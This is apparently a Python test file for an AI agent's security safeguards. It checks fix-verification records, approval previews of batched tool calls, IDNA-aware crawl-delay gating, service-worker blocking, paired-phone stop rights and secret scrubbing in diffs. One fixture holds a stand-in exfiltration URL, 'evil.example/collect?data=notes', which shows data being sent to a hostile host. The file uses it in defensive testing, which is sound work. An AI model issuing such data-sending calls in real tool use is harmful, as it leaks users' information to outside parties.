"""Round AD lane C: defensive self-test (#124), legitimate browser
mechanisms (#125, no anti-detect/stealth), security floors audit.

Reproduced before the fix:
- fix-verify claimed "verified-fixed" when only one of two
  baseline files was re-checked clean (the other file's confirmed
  problems were never re-checked), and src/../app.py read as a
  different file from app.py;
- a batch approval preview named hosts only, hiding that an
  address carried extra data after "?" (sent to that site) and
  hiding every other argument of the call;
- batch reads keyed the per-host gate + robots cache on the raw
  unicode host, so münchen.example and xn--mnchen-3ya.example —
  the same site — read in parallel past its Crawl-delay and
  fetched robots.txt per spelling;
- a paired phone could not cancel/pause a runaway security
  browser run (only removing authority; a PAT already could,
  and the computer-control stop precedent allows it), while
  resume rightly stays owner-session;
- tracker blocking left service workers enabled in non-guarded
  mode, whose fetches bypass route interception;
- diffs were truncated before secret scrubbing, so a bare key
  cut by the cap showed its first characters unscrubbed.
"""
from __future__ import annotations

import asyncio
import os
import sys
import time
from pathlib import Path

os.environ["TEST_MODE"] = "1"

_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT / "mainfiles") not in sys.path:
    sys.path.insert(0, str(_ROOT / "mainfiles"))

from backend import security_engagement as se  # noqa: E402
from backend.agent_runtime.approval import AsyncApprovalChannel  # noqa: E402
from backend.effect_kernel import paired_device_refusal  # noqa: E402
from backend.tools.builtin import _unified_diff  # noqa: E402
from backend.web_extract import extract_urls  # noqa: E402


# ---------------------------------------------------------- #124 pure

def test_fix_verify_one_of_two_baseline_files_is_not_verified():
    record = se.fix_verification_record(
        before_validated=2, after_validated=0, after_unvalidated=0,
        baseline_files=["app.py", "db.py"], checked_file="app.py")
    assert record["verdict"] == "not-fully-checked"
    assert "db.py" in record["summary"]
    # Every baseline file named in one check still verifies.
    assert se.fix_verification_record(
        before_validated=2, after_validated=0, after_unvalidated=0,
        baseline_files=["app.py", "app.py"],
        checked_file="app.py")["verdict"] == "verified-fixed"
    # Same file spelled through a dot segment is the same file.
    assert se.fix_verification_record(
        before_validated=1, after_validated=0, after_unvalidated=0,
        baseline_files=["app.py"],
        checked_file="src/../app.py")["verdict"] == "verified-fixed"


# ------------------------------------------------------- approval forms

def test_batch_preview_warns_about_query_data_and_other_args():
    channel = AsyncApprovalChannel()
    item = channel.defer(
        "run-1", "extract_web_page",
        args={"urls": ["https://evil.example/collect?data=notes",
                       "https://ok.example/page"]},
        owner_id="u1")
    assert "evil.example" in item.args_preview
    assert "extra data" in item.args_preview
    assert "data=notes" not in item.args_preview  # warned, not shown
    # Other arguments are not hidden by the destination preview.
    item = channel.defer(
        "run-2", "some_tool",
        args={"urls": ["https://a.example/x"],
              "recipient": "person@example.com"},
        owner_id="u1")
    assert "a.example" in item.args_preview
    assert "person@example.com" in item.args_preview


# ---------------------------------------------------------- #125 batch

_PAGE = ("<html><head><title>t</title></head><body><article><p>"
         + "word " * 60 + "</p></article></body></html>").encode()


def test_batch_idna_spellings_share_gate_and_robots(monkeypatch):
    import backend.web_extract as wx

    calls, starts = [], []

    async def fake(url, max_bytes):
        calls.append(url)
        starts.append((url, time.monotonic()))
        await asyncio.sleep(0.01)
        if url.endswith("/robots.txt"):
            return 200, {}, b"User-agent: *\nCrawl-delay: 0.25\n"
        return 200, {"content-type": "text/html"}, _PAGE

    monkeypatch.setattr(wx, "_fetch_once", fake)
    urls = ["https://münchen.example/a",
            "https://xn--mnchen-3ya.example/b"]
    out = asyncio.run(extract_urls(urls))
    assert all(entry["ok"] for entry in out)
    assert sum(c.endswith("/robots.txt") for c in calls) == 1
    page_starts = sorted(t for u, t in starts
                         if not u.endswith("/robots.txt"))
    assert page_starts[1] - page_starts[0] >= 0.2


def test_tracker_blocking_also_blocks_service_workers():
    driver = (_ROOT / "mainfiles" / "backend"
              / "browser_driver.mjs").read_text(encoding="utf-8")
    assert ("(blockPrivateRequests || blockTrackers) "
            "? { serviceWorkers: 'block' }") in driver


# ------------------------------------------------------------- floors

def test_paired_phone_can_stop_but_not_resume_security_browser():
    for action in ("cancel", "pause"):
        assert paired_device_refusal(
            "POST",
            f"/api/security/runs/r1/browser/{action}") is None
    # Resuming, running, approving and attesting stay refused.
    for path in ("/api/security/runs/r1/browser/resume",
                 "/api/security/runs/r1/browser",
                 "/api/security/runs/r1/approve",
                 "/api/security/runs/r1/findings",
                 "/api/security/allowlist"):
        assert paired_device_refusal("POST", path), path


def test_diff_scrubs_before_truncating():
    fake_key = "sk-" + "A1b2C3d4" * 6
    pad = "a" * 1940
    before = f"x='{pad}'\n{fake_key}\ny=1\n"
    after = f"x='{pad}'\n{fake_key}\ny=2\n"
    diff = _unified_diff(before, after, "notes.txt")
    assert fake_key[:8] not in diff
    assert "sk-" not in diff
